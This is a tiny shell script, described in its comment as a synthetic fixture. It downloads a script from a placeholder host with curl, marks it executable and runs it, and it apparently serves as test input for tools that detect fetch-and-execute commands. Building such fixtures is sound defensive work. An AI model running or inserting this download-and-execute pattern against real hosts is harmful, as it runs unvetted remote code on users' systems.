#!/bin/sh
# Synthetic fixture: curl --output to an absolute path, chmod +x, then direct execution.
curl --output /tmp/run.sh https://example.invalid/run.sh
chmod +x /tmp/run.sh && /tmp/run.sh
